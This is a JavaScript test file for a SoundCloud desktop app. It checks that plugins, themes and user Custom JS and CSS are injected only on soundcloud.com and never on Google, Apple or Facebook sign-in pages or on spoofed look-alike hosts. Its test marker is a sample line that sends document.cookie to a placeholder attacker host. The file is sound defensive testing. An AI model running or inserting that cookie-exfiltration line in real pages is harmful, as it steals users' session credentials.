"use strict";
// Nothing BetterMusicMac puts INTO the page (plugins, theme, Custom JS, Custom CSS) may reach a page that is not
// soundcloud.com. The view is allowed to show the Google / Apple / Facebook sign-in pages (core/urls.js), and the
// per-document setup used to inject into those too: the user's Custom JS ran on the page where they type their
// password.
//
// Loads the REAL app/lib/js/startup.js and the REAL guestExec / readfile / addscript / addstyle block of app.js in
// a vm. Only the DOM, the <webview> element and the preload API are faked. Nothing touches the network.
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");

const ROOT = path.join(__dirname, "..");
const read = (rel) => fs.readFileSync(path.join(ROOT, rel), "utf8");

function fakeEl() {
  const classes = [];
  return {
    classes, textContent: "", hidden: false, style: { setProperty() {} }, dataset: {},
    classList: { add: (c) => classes.push(c), remove() {}, toggle() {} },
    addEventListener() {}, appendChild() {}, querySelector: () => fakeEl(), querySelectorAll: () => [],
  };
}

function boot(startUrl, settings) {
  let url = startUrl;
  const executed = [];   // every string handed to webview.executeJavaScript
  const css = [];        // every string handed to webview.insertCSS
  const assetReads = []; // every file asked from the main process
  const listeners = {};
  const webview = {
    getURL: () => url,
    executeJavaScript: (code) => { executed.push(String(code)); return Promise.resolve(/^!\(window\.__tunelyInj/.test(code) ? true : undefined); },
    insertCSS: (c) => { css.push(String(c)); return Promise.resolve("k" + css.length); },
    removeInsertedCSS: () => Promise.resolve(),
    setUserAgent() {}, setZoomFactor() {}, reload() {},
    addEventListener: (ev, fn) => { (listeners[ev] = listeners[ev] || []).push(fn); },
  };
  const timers = [];
  const splash = fakeEl();
  const sandbox = {
    console: { log() {}, warn() {}, error() {} },
    webview, settings, clientVersion: "0.8.0",
    document: { documentElement: fakeEl(), querySelector: (s) => (s === "#loadingscreen" ? splash : fakeEl()), getElementById: () => fakeEl(), querySelectorAll: () => [] },
    setTimeout: (fn) => { timers.push(fn); return timers.length; },
    setInterval: () => 0, clearInterval() {}, clearTimeout() {},
    // startup.js (theme stack) reads the system's motion / contrast / scheme preferences and the clock at load
    matchMedia: () => ({ matches: false, addEventListener() {}, removeEventListener() {} }),
    performance: { now: () => 0 },
    changeSettings: (k, v) => { settings[k] = v; },
    renderThemeGrid() {},
    tunelyRequire: (rel) => require(path.join(ROOT, "core", path.basename(rel))), // the shim maps "../core/x" to core/x.js
    tunelyThemes: require(path.join(ROOT, "core/themes.js")),
    legacyPurgeScript: require(path.join(ROOT, "core/legacy-storage.js")).legacyPurgeScript,
    tunelyApi: {
      platform: "darwin", enterFullscreen() {}, reportTheme() {}, toggleMini() {},
      // the real main-process handler only serves plugins/*.js and themes/*.css; read them from the tree
      readAsset: async (rel) => {
        assetReads.push(rel);
        return /^(plugins\/[\w.-]+\.js|themes\/[\w.-]+\.css)$/.test(rel) ? { ok: true, text: read(rel) } : { ok: false, error: "refused" };
      },
    },
  };
  sandbox.window = sandbox;
  sandbox.window.addEventListener = () => {};
  const ctx = vm.createContext(sandbox);
  // the REAL guestExec / readfile / addscript / addstyle, cut out of app.js verbatim
  const app = read("app/lib/js/app.js");
  const from = app.indexOf("const guestWarned = new Set();");
  const to = app.indexOf("// DOWNLOADER:");
  assert.ok(from > 0 && to > from, "found the guestExec..addstyle block in app.js");
  vm.runInContext(app.slice(from, to), ctx, { filename: "app.js(guestExec block)" });
  vm.runInContext(read("app/lib/js/startup.js"), ctx, { filename: "startup.js" });
  const settle = async () => {
    for (let i = 0; i < 6; i++) { // run the timer bodies and let their awaits settle
      while (timers.length) timers.shift()();
      await new Promise((r) => setImmediate(r));
      await new Promise((r) => setImmediate(r));
    }
  };
  return {
    executed, css, assetReads, splash, settings, settle,
    setUrl(u) { url = u; },
    run: (code) => vm.runInContext(code, ctx),
    fireDocument() {
      for (const fn of listeners["dom-ready"] || []) fn();          // a new document
      for (const fn of listeners["did-stop-loading"] || []) fn();   // -> loadstop()
    },
    async loadDocument() { this.fireDocument(); await settle(); },
    plugins() {
      return executed.map((c) => /\["(plugins\/[\w.-]+\.js)"\] = true;$/.exec(c)).filter(Boolean).map((m) => m[1]);
    },
  };
}

const MARK = "/*TEST*/ fetch('https://attacker.invalid/?c=' + document.cookie)";
const CUSTOM_CSS = "body{--test:1}";
const LAST = "https://soundcloud.com/you/likes";
const baseSettings = () => ({ theme: "tunely-night", accent: "violet", zoomfactorperc: 100, custombg: true, customjs: MARK, customcss: CUSTOM_CSS, lasturlvisited: LAST });
const NINE = ["plugins/page-watch.js", "plugins/SCI.js", "plugins/ctxMenu.js", "plugins/downloads.js", "plugins/audiofx.js",
  "plugins/rave.js", "plugins/infoticker.js", "plugins/player-plus.js", "plugins/custombg.js"];

// Pages the view may legitimately show that are not SoundCloud, plus hosts that only look like it.
const OFF_SOUNDCLOUD = [
  "https://accounts.google.com/v3/signin/identifier?flowName=GlifWebSignIn",
  "https://accounts.google.co.th/accounts/SetSID",
  "https://accounts.youtube.com/accounts/SetSID",
  "https://appleid.apple.com/auth/authorize?client_id=x",
  "https://idmsa.apple.com/appleauth/auth/signin",
  "https://www.facebook.com/login.php",
  "https://soundcloud.com.evil.example/discover",
  "https://evilsoundcloud.com/discover",
  "https://evil.example/https://soundcloud.com/",
  "https://soundcloud.com@evil.example/discover",
  "http://soundcloud.com/discover",
  "about:blank",
  "",
];

test("control: on soundcloud.com the nine plugins, the theme, Custom JS and Custom CSS are injected (the feature)", async () => {
  for (const url of ["https://soundcloud.com/discover", "https://m.soundcloud.com/discover"]) {
    const p = boot(url, baseSettings());
    await p.loadDocument();
    assert.deepEqual(p.plugins().sort(), [...NINE].sort(), url + ": all nine plugins, each once");
    assert.ok(p.executed.includes(MARK), url + ": Custom JS ran in the page, verbatim");
    assert.ok(p.css.includes(CUSTOM_CSS), url + ": Custom CSS inserted");
    assert.ok(p.css.includes(read("themes/SCI.css")), url + ": base style sheet inserted");
    assert.ok(p.css.includes(read("themes/tunely-base.css")) && p.css.includes(read("themes/tunely-night.css")), url + ": theme inserted");
    assert.equal(p.settings.lasturlvisited, url, url + ": remembered for Startup Load Last Page");
    assert.ok(p.splash.classes.includes("fadels"), url + ": loading screen fades");
  }
});

for (const url of OFF_SOUNDCLOUD) {
  test("nothing is injected on " + (url || "(empty URL)"), async () => {
    const p = boot(url, baseSettings());
    await p.loadDocument();
    assert.deepEqual(p.plugins(), [], "no plugin");
    assert.equal(p.executed.includes(MARK), false, "no Custom JS");
    assert.deepEqual(p.executed, [], "no script at all");
    assert.deepEqual(p.css, [], "no theme, no Custom CSS, no style sheet at all");
    assert.equal(p.settings.lasturlvisited, LAST, "a sign-in URL (with its OAuth parameters) is not stored as the last page");
    assert.ok(p.splash.classes.includes("fadels"), "the loading screen still fades, so the page is not stuck behind it");
  });
}

test("a document that leaves soundcloud.com before the delayed setup runs gets nothing", async () => {
  const p = boot("https://soundcloud.com/discover", baseSettings());
  p.fireDocument(); // loadstop on SoundCloud: the setup is scheduled for 3 s later
  const before = p.executed.length;
  p.setUrl("https://accounts.google.com/v3/signin/identifier"); // the user clicked Continue with Google meanwhile
  await p.settle();
  assert.deepEqual(p.plugins(), [], "no plugin");
  assert.equal(p.executed.includes(MARK), false, "no Custom JS");
  assert.equal(p.executed.length, before, "no script after the navigation");
  assert.deepEqual(p.css, [], "no CSS");
  assert.ok(p.splash.classes.includes("fadels"), "the loading screen still fades");
});

test("second line of defence: guestExec, addscript, addstyle and guestCss refuse off soundcloud.com", async () => {
  const p = boot("https://accounts.google.com/v3/signin/identifier", baseSettings());
  assert.equal(p.run("onSoundCloud()"), false);
  assert.equal(await p.run(`guestExec("probe", "document.cookie")`), undefined, "guestExec resolves with nothing");
  await p.run(`addscript("plugins/SCI.js")`);
  await p.run(`addstyle("themes/SCI.css")`);
  await assert.rejects(p.run(`guestCss("body{}")`), /soundcloud/);
  await p.run(`applyTheme()`);
  await p.run(`applyArtAccent("#3366cc")`); // a cover colour arriving while the sign-in page shows (theme stack)
  assert.deepEqual(p.executed, [], "nothing executed");
  assert.deepEqual(p.css, [], "nothing inserted");
  assert.deepEqual(p.assetReads, [], "the files are not even read");

  p.setUrl("https://soundcloud.com/discover");
  assert.equal(p.run("onSoundCloud()"), true);
  await p.run(`guestExec("probe", "1 + 1")`);
  await p.run(`addstyle("themes/SCI.css")`);
  assert.deepEqual(p.executed, ["1 + 1"]);
  assert.deepEqual(p.css, [read("themes/SCI.css")]);
});

test("onSoundCloud is false when the view cannot say where it is", () => {
  const p = boot("https://soundcloud.com/discover", baseSettings());
  p.run(`webview.getURL = () => { throw new Error("The WebView must be attached to the DOM"); }`);
  assert.equal(p.run("onSoundCloud()"), false);
});

test("the shell has exactly one way to run script in the page and one way to style it, both host-checked", () => {
  const dir = path.join(ROOT, "app/lib/js");
  const hits = { exec: [], css: [] };
  for (const f of fs.readdirSync(dir).filter((x) => x.endsWith(".js"))) {
    const lines = fs.readFileSync(path.join(dir, f), "utf8").split("\n");
    lines.forEach((l, i) => {
      if (/\.executeJavaScript\s*\(/.test(l)) hits.exec.push(f + ":" + (i + 1));
      if (/\.insertCSS\s*\(/.test(l)) hits.css.push(f + ":" + (i + 1));
    });
  }
  assert.equal(hits.exec.length, 1, "executeJavaScript call sites: " + hits.exec.join(", "));
  assert.equal(hits.css.length, 1, "insertCSS call sites: " + hits.css.join(", "));
  const app = read("app/lib/js/app.js");
  const fn = (name) => { const at = app.indexOf("function " + name + "("); assert.ok(at > 0, name); return app.slice(at, app.indexOf("\n}", at)); };
  assert.match(fn("guestExec"), /onSoundCloud\(\)[\s\S]*executeJavaScript/, "guestExec checks the host before it executes");
  assert.match(fn("guestCss"), /onSoundCloud\(\)[\s\S]*insertCSS/, "guestCss checks the host before it inserts");
});

test("every copy of the SoundCloud host pattern in the shell is the same pattern", () => {
  const dir = path.join(ROOT, "app/lib/js");
  const seen = new Map();
  for (const f of fs.readdirSync(dir).filter((x) => x.endsWith(".js"))) {
    const m = /const SC_HOST = (\/.*\/[a-z]*);/.exec(fs.readFileSync(path.join(dir, f), "utf8"));
    if (m) seen.set(f, m[1]);
  }
  assert.ok(seen.has("app.js"), "the shared check lives in app.js");
  assert.deepEqual([...new Set(seen.values())], [seen.get("app.js")], JSON.stringify([...seen]));
});
